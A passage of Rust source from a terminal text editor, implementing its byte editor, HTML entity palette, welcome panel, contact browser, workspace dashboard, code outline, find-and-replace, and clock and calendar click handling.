            self.messages
                .warn(t!("msg.edit_bytes_no_buffer").to_string());
            return;
        };
        if tab.is_image() {
            self.messages
                .warn(t!("msg.edit_bytes_no_buffer").to_string());
            return;
        }
        self.edit
            .open_edit_bytes(crate::edit_bytes::Hex::from_bytes(tab.text().into_bytes()));
        self.edit_bytes_file = None;
    }

    /// Route a key to the open byte editor and act on its outcome.
    fn edit_bytes_key(&mut self, key: KeyEvent) {
        let page = usize::from(self.layout.edit_bytes.height).minus(1).max(1);
        let outcome = match self.edit.edit_bytes_mut() {
            Some(hex) => hex.handle_key(key, page),
            None => return,
        };
        match outcome {
            crate::edit_bytes::Outcome::Close => {
                self.edit.close_edit_bytes();
                self.edit_bytes_file = None;
            }
            crate::edit_bytes::Outcome::Save => self.save_edit_bytes(),
            crate::edit_bytes::Outcome::Consumed => {}
        }
    }

    /// Write the byte editor's bytes back into the active buffer and save. Bytes
    /// are decoded lossily to UTF-8 for the text buffer.
    fn save_edit_bytes(&mut self) {
        let Some(hex) = self.edit.edit_bytes_mut() else {
            return;
        };
        let bytes = hex.to_bytes().to_vec();
        // A binary file opened straight into the byte editor is written back byte
        // for byte; going through a text buffer would corrupt it (T571).
        if let Some(path) = self.edit_bytes_file.clone() {
            match crate::authority::current().write_atomic(&path, &bytes) {
                Ok(()) => {
                    hex.mark_saved();
                    self.status = t!("status.saved", path = path.display()).to_string();
                }
                Err(e) => self
                    .messages
                    .error(t!("msg.save_failed", error = e).to_string()),
            }
            return;
        }
        let text = String::from_utf8_lossy(&bytes).into_owned();
        if let Some(tab) = self.editor.active_tab_mut() {
            tab.editor.set_content(&text);
            tab.dirty = true;
        }
        hex.mark_saved();
        self.run_action("file.save");
    }

    // ----- X11 color palette ----------------------------------------------

    // ----- Media-type (MIME) picker ---------------------------------------

    // ----- HTML character palette -----------------------------------------

    /// Open the HTML character-entity palette.
    pub(super) fn open_html_panel(&mut self) {
        self.html_panel = Some(HtmlPanel::open());
    }

    /// Handle a key in the HTML entity palette: navigation keys move, Enter inserts the
    /// highlighted entity's glyph (palette stays open), Esc closes.
    fn html_key(&mut self, key: KeyEvent) {
        let page = (usize::from(self.layout.html_panel.height)).max(1);
        if crate::app::picker_panels::list_panel_full_nav_key(
            self.html_panel.as_mut(),
            key.code,
            page,
        ) {
            return;
        }
        match key.code {
            // Enter inserts and keeps the panel open so several entities can be
            // picked in a row; Esc closes it.
            KeyCode::Enter => self.insert_selected_html(),
            KeyCode::Esc => self.html_panel = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the HTML palette: a click inserts the text of the cell under the
    /// pointer (the glyph, the name, or the numeric code).
    fn html_mouse(&mut self, mouse: MouseEvent) {
        let r = self.layout.html_panel;
        let Some(row_in_view) = crate::app::hit::left_click_row(r, mouse) else {
            return;
        };
        let rel_col = usize::from(mouse.column.minus(r.x));
        // A click picks the individual cell under the pointer — glyph, name, or
        // code — and inserts just that cell's text.
        let cell = self.html_panel.as_mut().and_then(|p| {
            let idx = p.scroll.plus(row_in_view);
            if !p.select_index(idx) {
                return None;
            }
            p.selected_entity()
                .map(|entity| html_cell_at(entity, rel_col))
        });
        if let Some(text) = cell {
            let area = self.layout.editor;
            if self.editor.insert_str(&text, area) {
                self.status = t!("status.html_inserted", name = text).to_string();
            }
        }
    }

    /// Insert the highlighted entity's glyph into the active editor (leaving the
    /// panel open) — the keyboard equivalent of clicking the glyph cell. No-op
    /// when there is no editable buffer.
    fn insert_selected_html(&mut self) {
        let Some(p) = self.html_panel.as_ref() else {
            return;
        };
        let Some(entity) = p.selected_entity() else {
            self.messages
                .error(t!("msg.command_failed", error = "selected: out of range").to_string());
            return;
        };
        let glyph = entity.glyph.to_string();
        let area = self.layout.editor;
        if self.editor.insert_str(&glyph, area) {
            self.status = t!("status.html_inserted", name = glyph).to_string();
        }
    }

    // ----- Welcome panel --------------------------------------------------

    /// Open the welcome panel with the localized welcome text.
    fn open_welcome(&mut self) {
        self.welcome = Some(WelcomePanel::open(Self::welcome_lines()));
    }

    /// The welcome text from the i18n catalog, split into lines.
    fn welcome_lines() -> Vec<String> {
        t!("welcome.body").lines().map(str::to_string).collect()
    }

    /// License/about information sourced from the crate metadata (`Cargo.toml`,
    /// via the `CARGO_PKG_*` build-time environment variables).
    fn license_lines() -> Vec<String> {
        let authors = env!("CARGO_PKG_AUTHORS").replace(':', ", ");
        vec![
            format!("{} {}", env!("CARGO_PKG_NAME"), env!("CARGO_PKG_VERSION")),
            String::new(),
            env!("CARGO_PKG_DESCRIPTION").to_string(),
            String::new(),
            format!(
                "{}: {}",
                t!("help.license.field_license"),
                env!("CARGO_PKG_LICENSE")
            ),
            format!(
                "{}: {}",
                t!("help.license.field_repository"),
                env!("CARGO_PKG_REPOSITORY")
            ),
            format!("{}: {}", t!("help.license.field_authors"), authors),
            String::new(),
            t!("help.license.trademarks").to_string(),
        ]
    }

    /// "Report an issue" help text plus the issue-tracker URL.
    fn report_issue_lines() -> Vec<String> {
        let mut lines: Vec<String> = t!("help.report_issue.body")
            .lines()
            .map(str::to_string)
            .collect();
        lines.push(String::new());
        lines.push(format!("{}/issues", env!("CARGO_PKG_REPOSITORY")));
        lines
    }

    /// The privacy statement from the i18n catalog, split into lines.
    fn privacy_lines() -> Vec<String> {
        t!("help.privacy.body")
            .lines()
            .map(str::to_string)
            .collect()
    }

    /// Handle a key in the welcome panel: navigation keys scroll; Esc, Enter, F1 or `q` close
    /// it. A command key the panel has no use for ([`App::welcome_passes_key`]:
    /// a `Ctrl` or `Alt` chord, another function key, a modal keymap's `:`)
    /// closes it and returns `false`, so the key goes on as if the panel had
    /// not been open: the keymap's quit chord quits from the first-launch
    /// welcome as from the editor (T932). Returns `true` when the key was
    /// used here.
    fn welcome_key(&mut self, key: KeyEvent) -> bool {
        if self.welcome_passes_key(&key) {
            self.welcome = None;
            return false;
        }
        let page = (usize::from(self.layout.welcome.height)).max(1);
        match key.code {
            KeyCode::Up => {
                if let Some(w) = self.welcome.as_mut() {
                    w.up();
                }
            }
            KeyCode::Down => {
                if let Some(w) = self.welcome.as_mut() {
                    w.down(page);
                }
            }
            KeyCode::PageUp => {
                if let Some(w) = self.welcome.as_mut() {
                    w.page_up(page);
                }
            }
            KeyCode::PageDown | KeyCode::Char(' ') => {
                if let Some(w) = self.welcome.as_mut() {
                    w.page_down(page);
                }
            }
            KeyCode::Home => {
                if let Some(w) = self.welcome.as_mut() {
                    w.page_up(w.len());
                }
            }
            KeyCode::End => {
                // Past the last line, then clamped back so the last page is in view
                // (`page_down(w.len())` would clamp against a viewport as tall as the
                // whole text and never leave the top).
                if let Some(w) = self.welcome.as_mut() {
                    w.scroll = w.len();
                    w.clamp(page);
                }
            }
            KeyCode::Esc | KeyCode::Enter | KeyCode::F(1) | KeyCode::Char('q') => {
                self.welcome = None;
            }
            _ => {}
        }
        true
    }

    /// Handle a mouse event in the welcome panel: the wheel scrolls it.
    fn welcome_mouse(&mut self, mouse: MouseEvent) {
        let page = (usize::from(self.layout.welcome.height)).max(1);
        match mouse.kind {
            MouseEventKind::ScrollUp => {
                if let Some(w) = self.welcome.as_mut() {
                    w.up();
                }
            }
            MouseEventKind::ScrollDown => {
                if let Some(w) = self.welcome.as_mut() {
                    w.down(page);
                }
            }
            _ => {}
        }
    }

    // ----- Contacts (vCard browser) ---------------------------------------

    /// Open the contact browser over the configured vCard directory (or the
    /// workspace root), parsing each `.vcf`'s display name.
    pub(super) fn open_contacts(&mut self) {
        let dir = if self.settings.contacts_dir.trim().is_empty() {
            self.root.clone()
        } else {
            PathBuf::from(self.settings.contacts_dir.trim())
        };
        let mut contacts = Vec::new();
        if let Ok(read) = std::fs::read_dir(&dir) {
            for entry in read.flatten() {
                let path = entry.path();
                let is_vcf = path
                    .extension()
                    .and_then(|e| e.to_str())
                    .is_some_and(|e| e.eq_ignore_ascii_case("vcf"));
                if !is_vcf {
                    continue;
                }
                let name = std::fs::read_to_string(&path)
                    .ok()
                    .map(|t| crate::vcard_parser::parse(&t).display_name())
                    .filter(|n| n != "(unnamed)")
                    .unwrap_or_else(|| {
                        path.file_stem()
                            .map_or_default(|s| s.to_string_lossy().into_owned())
                    });
                contacts.push(crate::contact_panel::Contact { name, path });
            }
        }
        contacts.sort_by_key(|c| c.name.to_lowercase());
        if contacts.is_empty() {
            self.status = t!("status.no_contacts").to_string();
        }
        self.contacts = Some(ContactPanel::open(contacts));
    }

    // ----- File Information panel -----------------------------------------

    // ----- Text Information panel -----------------------------------------

    // ----- Markdown preview -----------------------------------------------

    // ----- Snippets -------------------------------------------------------

    // ----- System Information panel ---------------------------------------

    // ----- workspace dashboard ----------------------------------------------

    /// Open the Workspace Dashboard and kick off the background metric
    /// computations (a recursive disk-usage sum, a recursive file count, and
    /// the git commit count).
    pub(super) fn open_dashboard(&mut self) {
        // Idempotent while already open: re-invoking the action must not spawn
        // another batch of metric threads (and another `du` scan) on top of the
        // in-flight one. Reopening after a close (`dashboard_rx` cleared) does
        // recompute.
        if self.dashboard.is_some() && self.dashboard_rx.is_some() {
            return;
        }
        let folder = self
            .root
            .file_name()
            .map(|s| s.to_string_lossy().into_owned())
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| self.root.display().to_string());
        self.dashboard = Some(Dashboard::new(folder));

        if let Some(prev) = self.dashboard_cancel.take() {
            prev.store(true, std::sync::atomic::Ordering::Relaxed);
        }
        let cancel = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let (tx, rx) = std::sync::mpsc::channel();
        let root = self.root.clone();

        let dtx = tx.clone();
        let droot = root.clone();
        let dlocale = rust_i18n::locale().to_string();
        let disk_cancel = std::sync::Arc::clone(&cancel);
        std::thread::spawn(move || {
            let size = dir_size(&droot, &disk_cancel);
            if !disk_cancel.load(std::sync::atomic::Ordering::Relaxed) {
                let _ = dtx.send(DashMsg::Disk(vix_byte_size::human_bytes_for_locale(
                    size, &dlocale,
                )));
            }
        });

        let ftx = tx.clone();
        let froot = root.clone();
        let files_cancel = std::sync::Arc::clone(&cancel);
        std::thread::spawn(move || {
            let files = count_files(&froot, &files_cancel);
            if !files_cancel.load(std::sync::atomic::Ordering::Relaxed) {
                let _ = ftx.send(DashMsg::Files(files));
            }
        });

        let commits_cancel = std::sync::Arc::clone(&cancel);
        std::thread::spawn(move || {
            if !commits_cancel.load(std::sync::atomic::Ordering::Relaxed) {
                let _ = tx.send(DashMsg::Commits(repo_commit_count(&root)));
            }
        });

        self.dashboard_rx = Some(rx);
        self.dashboard_cancel = Some(cancel);
    }

    /// Close the dashboard and drop its pending metrics channel so late results are discarded.
    fn close_dashboard(&mut self) {
        self.dashboard = None;
        self.dashboard_rx = None;
        if let Some(cancel) = self.dashboard_cancel.take() {
            cancel.store(true, std::sync::atomic::Ordering::Relaxed);
        }
    }

    /// Whether the dashboard is open with metrics still computing (the run loop
    /// ticks faster then, so values appear promptly).
    #[must_use]
    pub fn dashboard_loading(&self) -> bool {
        self.dashboard.as_ref().is_some_and(|d| !d.is_complete())
    }

    /// Drain any finished dashboard metrics into the open panel.
    pub fn poll_dashboard(&mut self) {
        let Some(d) = self.dashboard.as_mut() else {
            self.dashboard_rx = None;
            return;
        };
        let Some(rx) = self.dashboard_rx.as_ref() else {
            return;
        };
        while let Ok(m) = rx.try_recv() {
            match m {
                DashMsg::Disk(s) => d.disk_usage = Some(s),
                DashMsg::Files(n) => d.file_count = Some(n),
                DashMsg::Commits(n) => d.commit_count = Some(n),
            }
        }
    }

    // ----- code outline ---------------------------------------------------

    /// Open the outline panel for the active buffer, selecting the symbol the
    /// cursor is currently inside. Reports a status when there are no symbols.
    fn open_outline(&mut self) {
        let cursor_line = self.editor.cursor_1based().0;
        let entries: Vec<crate::outline_panel::Entry> = self
            .editor
            .active_tab()
            .filter(|t| !t.is_image())
            .map_or_default(|t| {
                crate::palette::symbols(&t.text())
                    .into_iter()
                    .map(|s| crate::outline_panel::Entry {
                        kind: s.kind,
                        name: s.name,
                        line: s.line,
                    })
                    .collect()
            });
        if entries.is_empty() {
            self.status = t!("status.outline_empty").into();
            return;
        }
        let mut outline = Outline::new(entries);
        outline.select_nearest(cursor_line);
        self.outline = Some(outline);
    }

    /// Handle a key in the document outline: navigation keys move, Enter jumps to the
    /// heading/symbol in the buffer, Esc closes.
    fn outline_key(&mut self, key: KeyEvent) {
        let page = (usize::from(self.layout.outline.height)).max(1);
        if crate::app::picker_panels::list_panel_full_nav_key(self.outline.as_mut(), key.code, page)
        {
            return;
        }
        match key.code {
            KeyCode::Enter => self.jump_to_outline(),
            KeyCode::Esc => self.outline = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the outline: a click selects a row and jumps to it.
    fn outline_mouse(&mut self, mouse: MouseEvent) {
        let r = self.layout.outline;
        let Some(row) = crate::app::hit::left_click_row(r, mouse) else {
            return;
        };
        if let Some(o) = self.outline.as_mut() {
            let idx = o.scroll.plus(row);
            if o.select_index(idx) {
                self.jump_to_outline();
            }
        }
    }

    /// Jump the cursor to the highlighted outline symbol and close the panel.
    fn jump_to_outline(&mut self) {
        let Some(line) = self
            .outline
            .as_ref()
            .and_then(crate::outline_panel::Outline::selected_line)
        else {
            return;
        };
        self.outline = None;
        self.with_jump(|s| {
            let area = s.editor_view();
            s.editor.goto(line, None, area);
            s.focus = Focus::Editor;
        });
    }

    /// Toggle the persistent outline sidebar and persist the preference.
    fn toggle_outline_dock(&mut self) {
        self.settings.secondary_panels.show_outline_dock =
            !self.settings.secondary_panels.show_outline_dock;
        self.refresh_outline_dock();
    }

    /// Rebuild the outline sidebar's symbol list when the active buffer changes,
    /// and keep its highlight on the symbol nearest the cursor. Cheap between
    /// changes (cached by tab + revision). Called once per event-loop iteration.
    pub fn refresh_outline_dock(&mut self) {
        if !self.settings.secondary_panels.show_outline_dock {
            self.outline_dock = None;
            self.outline_dock_key = None;
            return;
        }
        let key = self
            .editor
            .active_tab()
            .filter(|t| !t.is_image())
            .map(|t| (self.editor.active, t.editor.revision()));
        let Some(key) = key else {
            self.outline_dock = None;
            self.outline_dock_key = None;
            return;
        };
        if self.outline_dock_key != Some(key) {
            self.outline_dock_key = Some(key);
            let entries: Vec<crate::outline_panel::Entry> =
                self.editor.active_tab().map_or_default(|t| {
                    crate::palette::symbols(&t.text())
                        .into_iter()
                        .map(|s| crate::outline_panel::Entry {
                            kind: s.kind,
                            name: s.name,
                            line: s.line,
                        })
                        .collect()
                });
            self.outline_dock = if entries.is_empty() {
                None
            } else {
                Some(Outline::new(entries))
            };
        }
        if let Some(o) = self.outline_dock.as_mut() {
            let cur = self
                .editor
                .active_tab()
                .map_or(1, |t| t.editor.cursor_line().plus(1));
            o.select_nearest(cur);
        }
    }

    /// Jump the editor to the outline-sidebar row at viewport index `row`.
    fn outline_dock_click(&mut self, row: usize) {
        let Some(o) = self.outline_dock.as_mut() else {
            return;
        };
        let idx = o.scroll.plus(row);
        let Some(line) = o.entries.get(idx).map(|e| e.line) else {
            return;
        };
        o.selected = idx;
        self.with_jump(|s| {
            let area = s.editor_view();
            s.editor.goto(line, None, area);
            s.focus = Focus::Editor;
        });
    }

    // ----- command palette ------------------------------------------------

    // ----- search / replace ----------------------------------------------

    /// Open the Find box, in Find-and-Replace mode when `replacing`.
    fn start_search(&mut self, replacing: bool) -> &mut SearchBar {
        self.vi_search_origin = if replacing || !self.vi_normal_mode() {
            None
        } else {
            self.editor.active_tab().map(|t| t.editor.get_cursor())
        };
        self.search.insert(SearchBar::new(replacing))
    }

    /// Move the find box to its next scope (buffer → files → workspace → buffer)
    /// and act on it.
    ///
    /// This is what replaced the separate **Find in Files…** and **Find in
    /// Workspace…** menu items: one dialog, with the place to look as an option
    /// inside it. Widening carries the query, the replacement, and the
    /// case/regex toggles to the surface that can show that many results — the
    /// workspace panel for **Files**, the bottom dock for **Workspace** — so
    /// nothing is retyped. Cycling back to **Buffer** returns to the find box
    /// with the query it had.
    fn widen_search_scope(&mut self) {
        let Some(bar) = self.search.as_mut() else {
            return;
        };
        let scope = bar.cycle_scope();
        let (query, replace, replacing, case_sensitive, regex) = (
            bar.query.clone(),
            bar.replace.clone(),
            bar.flags.contains(SearchFlags::REPLACING),
            bar.flags.contains(SearchFlags::CASE_SENSITIVE),
            bar.flags.contains(SearchFlags::REGEX),
        );
        match scope {
            Scope::Buffer => {}
            Scope::Files => {
                self.search = None;
                self.build_file_index();
                let mut panel = WorkspaceSearch::new(replacing);
                panel.query = query;
                panel.replace = replace;
                panel
                    .flags
                    .set(WorkspaceFlags::CASE_SENSITIVE, case_sensitive);
                panel.flags.set(WorkspaceFlags::REGEX, regex);
                self.workspace_search = Some(panel);
                self.request_workspace_search();
            }
            Scope::Workspace => {
                self.search = None;
                if query.is_empty() {
                    // Nothing to list yet: ask for the pattern, as the dock
                    // search does when invoked on its own.
                    self.prompt = Some(Prompt::new(
                        PromptKind::SearchToDock,
                        t!("prompt.search_dock").to_string(),
                    ));
                } else {
                    self.search_workspace_to_dock(&query, case_sensitive, regex);
                }
            }
        }
    }

    /// Whether typing in the search box should live-preview the next match.
    /// Interactive (query-replace) mode keeps the cursor put until it begins.
    fn search_should_preview(&self) -> bool {
        self.search
            .as_ref()
            .is_some_and(|s| !s.flags.contains(SearchFlags::INTERACTIVE) && s.field == Field::Query)
    }

    /// Recompute and apply search-highlight marks for the active buffer, then
    /// move the cursor to the next/previous match.
    fn find_step(&mut self, forward: bool) {
        // While the find box is open, use its (possibly empty) query; once closed,
        // repeat the last completed search so Find Next / Previous keep working.
        let pat = if self.search.is_some() {
            self.search
                .as_ref()
                .and_then(super::search::SearchBar::pattern)
        } else {
            self.last_search.clone()
        };
        let Some(pat) = pat else {
            if self.search.is_some() {
                self.clear_marks();
            } else {
                // Nothing remembered yet: fall back to the selection / word.
                self.find_selection(forward);
            }
            return;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                if let Some(s) = self.search.as_mut() {
                    s.status = t!("msg.bad_regex", error = e).to_string();
                }
                return;
            }
        };
        self.last_search = Some(pat);
        let (index, total) = self.find_with(&re, forward);
        let msg = Self::match_status(index, total);
        if let Some(s) = self.search.as_mut() {
            s.status = msg;
        } else {
            self.status = msg;
        }
    }

    /// Format a "N of M matches" status (or the no-matches message).
    fn match_status(index: usize, total: usize) -> String {
        if total == 0 {
            t!("status.no_matches").to_string()
        } else {
            t!("status.match_of", index = index, total = total).to_string()
        }
    }

    /// Find next/previous occurrence of the current selection (or, with no
    /// selection, the word under the cursor) — independent of the search bar.
    fn find_selection(&mut self, forward: bool) {
        let selected = self
            .editor
            .active_tab_mut()
            .and_then(|t| t.editor.get_selection_text());
        let query = selected
            .filter(|s| !s.trim().is_empty())
            .or_else(|| self.symbol_under_cursor());
        let Some(query) = query else {
            self.status = t!("status.no_selection").to_string();
            return;
        };
        let pat = regex::escape(&query);
        let Ok(re) = Regex::new(&pat) else {
            return;
        };
        self.last_search = Some(pat);
        let (index, total) = self.find_with(&re, forward);
        self.status = Self::match_status(index, total);
    }

    /// Mark every match of `re` in the active buffer and move the cursor to the
    /// next/previous one (wrapping at the ends). Returns `(index, total)` where
    /// `index` is the 1-based position of the landed-on match; zero matches
    /// clears the marks and returns `(0, 0)`.
    fn find_with(&mut self, re: &Regex, forward: bool) -> (usize, usize) {
        let area = self.editor_view();
        let Some(t) = self.editor.active_tab_mut() else {
            return (0, 0);
        };
        let content = t.text();
        let matches = crate::find_panel::matches(&content, re);
        let (Some(&first), Some(&last)) = (matches.first(), matches.last()) else {
            t.editor.remove_marks();
            return (0, 0);
        };
        let marks: Vec<(usize, usize, &str)> =
            matches.iter().map(|(s, e)| (*s, *e, SEARCH_MARK)).collect();
        t.editor.set_marks(marks);

        // Pick the next/previous match relative to the cursor, wrapping around
        // the ends (first match after the last, last match before the first).
        let cur = t.editor.get_cursor();
        let (target_idx, target) = if forward {
            matches
                .iter()
                .copied()
                .enumerate()
                .find(|(_, (s, _))| *s > cur)
                .unwrap_or((0, first)) // past the last match: wrap to the first
        } else {
            matches
                .iter()
                .copied()
                .enumerate()
                .rev()
                .find(|(_, (s, _))| *s < cur)
                .unwrap_or((matches.len().minus(1), last)) // before the first: wrap to the last
        };
        t.editor.set_cursor(target.0);
        t.editor
            .set_selection(Some(Selection::new(target.0, target.1)));
        t.editor.focus(&area);
        (target_idx.plus(1), matches.len())
    }

    /// Remove the search-match highlights from the active buffer.
    fn clear_marks(&mut self) {
        if let Some(t) = self.editor.active_tab_mut() {
            t.editor.remove_marks();
        }
    }

    /// Close the Find box. Match highlights are kept when `sticky_search_highlight` is on,
    /// otherwise cleared.
    fn end_search(&mut self) {
        // Sticky highlights stay visible after the Find box closes; otherwise
        // clear them. Either way the search bar itself goes away.
        if !self.settings.misc.sticky_search_highlight {
            self.clear_marks();
        }
        self.search = None;
    }

    /// Toggle the search-match highlights for the active buffer: clear them if
    /// any are shown, otherwise re-highlight the last search term.
    fn toggle_search_highlight(&mut self) {
        let has = self
            .editor
            .active_tab()
            .is_some_and(|t| t.editor.has_marks());
        if has {
            self.clear_marks();
            self.status = t!("status.highlights_off").into();
            return;
        }
        let Some(pat) = self.last_search.clone() else {
            self.status = t!("status.no_matches").into();
            return;
        };
        let Ok(re) = Regex::new(&pat) else {
            return;
        };
        let count = self.highlight_all(&re);
        self.status = if count == 0 {
            t!("status.no_matches").into()
        } else {
            t!("status.matches", count = count).to_string()
        };
    }

    /// Highlight every match of `re` in the active buffer without moving the
    /// cursor. Returns the match count.
    fn highlight_all(&mut self, re: &Regex) -> usize {
        let Some(t) = self.editor.active_tab_mut() else {
            return 0;
        };
        let content = t.text();
        let matches = crate::find_panel::matches(&content, re);
        if matches.is_empty() {
            t.editor.remove_marks();
            return 0;
        }
        let marks: Vec<(usize, usize, &str)> =
            matches.iter().map(|(s, e)| (*s, *e, SEARCH_MARK)).collect();
        t.editor.set_marks(marks);
        matches.len()
    }

    /// Handle a key in the Find box: Esc closes; F3/Shift+F3 step; Tab switches between the
    /// find and replace fields; Enter steps, replaces all (replace mode, on the replace field
    /// or with Alt) or starts interactive query-replace; Alt+C/S/W/R/H toggle case, smart case,
    /// whole word, regex and replace mode, Alt+I widens the scope; other keys edit the active
    /// field, live-previewing the match.
    fn search_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Esc => self.end_search(),
            KeyCode::F(3) if Self::shift(&key) => self.find_step(false),
            KeyCode::F(3) => self.find_step(true),
            KeyCode::Tab => {
                if let Some(s) = self.search.as_mut() {
                    s.toggle_field();
                }
            }
            KeyCode::Enter => {
                let interactive = self
                    .search
                    .as_ref()
                    .is_some_and(|s| s.flags.contains(SearchFlags::INTERACTIVE));
                let replacing = self
                    .search
                    .as_ref()
                    .is_some_and(|s| s.flags.contains(SearchFlags::REPLACING));
                let on_replace_field =
                    self.search.as_ref().map(|s| s.field) == Some(Field::Replace);
                if interactive {
                    self.begin_query_replace();
                } else if replacing && (Self::alt(&key) || on_replace_field) {
                    self.replace_all();
                } else if let Some(origin) = self.vi_search_origin.take()
                    && !replacing
                {
                    // Vi/Spacemacs (T846): `/pattern<CR>` ends the search, as
                    // in Vim — the first match after where `/` was typed, the
                    // keyboard back on the buffer in Normal mode, the cursor on
                    // the match; `n`/`N` repeat it.
                    if let Some(t) = self.editor.active_tab_mut() {
                        t.editor.set_cursor(origin);
                    }
                    self.find_step(true);
                    self.end_search();
                    if let Some(t) = self.editor.active_tab_mut() {
                        t.editor.clear_selection();
                    }
                } else {
                    self.find_step(true);
                }
            }
            KeyCode::Backspace => {
                if let Some(s) = self.search.as_mut() {
                    s.active_field_mut().pop();
                }
                if self.search_should_preview() {
                    self.find_step(true);
                }
            }
            // `Alt+I` widens the search instead of the user closing the box and
            // finding another menu item; it takes the query, the replacement,
            // and the toggles with it.
            KeyCode::Char('i' | 'I') if Self::alt(&key) => self.widen_search_scope(),
            KeyCode::Char(c) if Self::alt(&key) => {
                if let Some(s) = self.search.as_mut() {
                    match c.to_ascii_lowercase() {
                        'c' => s.flags.toggle(SearchFlags::CASE_SENSITIVE),
                        's' => s.flags.toggle(SearchFlags::SMART_CASE),
                        'w' => s.flags.toggle(SearchFlags::WHOLE_WORD),
                        'r' => s.flags.toggle(SearchFlags::REGEX),
                        // Replace is a mode of this dialog, not a separate one.
                        // `h` as in the `Ctrl+H` every other editor uses; `Alt+P`
                        // is taken by `search.prev_selection`.
                        'h' => s.toggle_replace(),
                        _ => {}
                    }
                }
                // Toggles never move the cursor while in interactive mode.
                if self
                    .search
                    .as_ref()
                    .is_some_and(|s| !s.flags.contains(SearchFlags::INTERACTIVE))
                {
                    self.find_step(true);
                }
            }
            KeyCode::Char(c) => {
                if let Some(s) = self.search.as_mut() {
                    s.active_field_mut().push(c);
                }
                if self.search_should_preview() {
                    self.find_step(true);
                }
            }
            _ => {}
        }
    }

    /// A left click inside the find / replace box: a Case/Word/Regex toggle
    /// button flips that option; an Once/Ask/All button runs that replacement; a
    /// click on a field row focuses that field. Clicks elsewhere are ignored so
    /// the box stays open.
    fn search_mouse(&mut self, mouse: MouseEvent) {
        if !matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left)) {
            return;
        }
        let (col, row) = (mouse.column, mouse.row);
        let hit = |r: Rect| rect_contains(r, col, row);

        if hit(self.layout.search_scope) {
            self.widen_search_scope();
            return;
        }
        // Replace action buttons.
        if hit(self.layout.search_once) {
            self.replace_once();
            return;
        }
        if hit(self.layout.search_ask) {
            self.begin_query_replace();
            return;
        }
        if hit(self.layout.search_all) {
            self.replace_all();
            return;
        }
        let Some(s) = self.search.as_mut() else {
            return;
        };
        // The Replace option: the same move as `Alt+H`.
        if hit(self.layout.search_replace_toggle) {
            s.toggle_replace();
            return;
        }
        // Toggle buttons.
        if hit(self.layout.search_case)
            || hit(self.layout.search_smartcase)
            || hit(self.layout.search_word)
            || hit(self.layout.search_regex)
        {
            if hit(self.layout.search_case) {
                s.flags.toggle(SearchFlags::CASE_SENSITIVE);
            } else if hit(self.layout.search_smartcase) {
                s.flags.toggle(SearchFlags::SMART_CASE);
            } else if hit(self.layout.search_word) {
                s.flags.toggle(SearchFlags::WHOLE_WORD);
            } else {
                s.flags.toggle(SearchFlags::REGEX);
            }
            if !s.flags.contains(SearchFlags::INTERACTIVE) {
                self.find_step(true);
            }
            return;
        }

        // Field rows: Find is row 0; in replace mode Replace is row 2.
        let r = self.layout.search;
        if !rect_contains(r, col, row) {
            return;
        }
        let rel = row.minus(r.y);
        if rel == 0 {
            s.field = Field::Query;
        } else if s.flags.contains(SearchFlags::REPLACING) && rel == 2 {
            s.field = Field::Replace;
        }
    }

    /// Replace the next match at or after the cursor once, then highlight the
    /// following match (the find box stays open).
    fn replace_once(&mut self) {
        let area = self.editor_view();
        let Some(sb) = self.search.as_mut() else {
            return;
        };
        let Some(pat) = sb.pattern() else {
            return;
        };
        let re = match Regex::new(&pat) {
            Ok(r) => r,
            Err(e) => {
                sb.status = t!("msg.bad_regex", error = e).to_string();
                return;
            }
        };
        let regex = sb.flags.contains(SearchFlags::REGEX);
        let template = if regex {
            crate::find_panel::unescape(&sb.replace)
        } else {
            sb.replace.clone()
        };
        let Some(t) = self.editor.active_tab_mut() else {
            return;
        };
        let from = t.editor.get_cursor();
        let replaced = match next_match_from(t, &re, from) {
            Some(current) => {
                let resume = do_replace(t, &re, regex, &template, current);
                t.dirty = true;
                t.preview = false;
                if let Some(next) = next_match_from(t, &re, resume) {
                    highlight_match(t, next.0, next.1, area);
                }
                true
            }
            None => false,
        };
        sb.status = if replaced {
            t!("status.replaced", count = 1).to_string()
        } else {
            t!("status.qr_no_matches").to_string()
        };
    }

    /// The calendar's first weekday, from `settings.calendar_first_weekday`
    /// (T797). The drawn grid and the mouse hit-test both read it here, so
    /// they always agree; reading it at the point of use makes a settings
    /// reload take effect on the next frame.
    pub(crate) fn calendar_first_weekday(&self) -> jiff::civil::Weekday {
        crate::calendar::parse_first_weekday(&self.settings.calendar_first_weekday)
    }

    /// `strftime` pattern for inserting a clicked calendar day, by locale code.
    fn locale_date_pattern_for(locale: &str) -> &'static str {
        match locale {
            "en" => "%m/%d/%Y",
            "de" => "%d.%m.%Y",
            "fr" | "es" | "cy" => "%d/%m/%Y",
            _ => "%Y-%m-%d",
        }
    }

    /// `strftime` pattern for inserting a clicked calendar day, by active locale.
    fn locale_date_pattern() -> &'static str {
        Self::locale_date_pattern_for(&rust_i18n::locale())
    }

    /// A left click in the clock box inserts the clicked time row into the active
    /// editor; the box stays open so several values can be picked. A click
    /// outside the box closes it.
    fn clock_mouse(&mut self, mouse: MouseEvent) {
        if !matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left)) {
            return;
        }
        let r = self.layout.clock;
        if !rect_contains(r, mouse.column, mouse.row) {
            self.visible.set(Visible::CLOCK, false);
            return;
        }
        let row = usize::from(mouse.row.minus(r.y));
        if row < self.clock.row_count() {
            self.clock.select(row);
            let now = crate::clock::now_local();
            match self.clock.selected_value(&now) {
                Some(Ok(text)) => {
                    let area = self.editor_view();
                    self.editor.insert_str(&text, area);
                }
                Some(Err(e)) => self
                    .messages
                    .error(t!("msg.command_failed", error = e.to_string()).to_string()),
                None => {}
            }
        }
    }

    /// A left click in the calendar box inserts text into the active editor: one
    /// of the three date-time info lines, or a clicked day formatted per locale.
    /// A click outside the box closes it. The box stays open after an insert so
    /// several values can be picked.
    fn calendar_mouse(&mut self, mouse: MouseEvent) {
        if !matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left)) {
            return;
        }
        let r = self.layout.calendar;
        if !rect_contains(r, mouse.column, mouse.row) {
            self.visible.set(Visible::CALENDAR, false);
            return;
        }
        let rel_y = mouse.row.minus(r.y);
        let rel_x = mouse.column.minus(r.x);
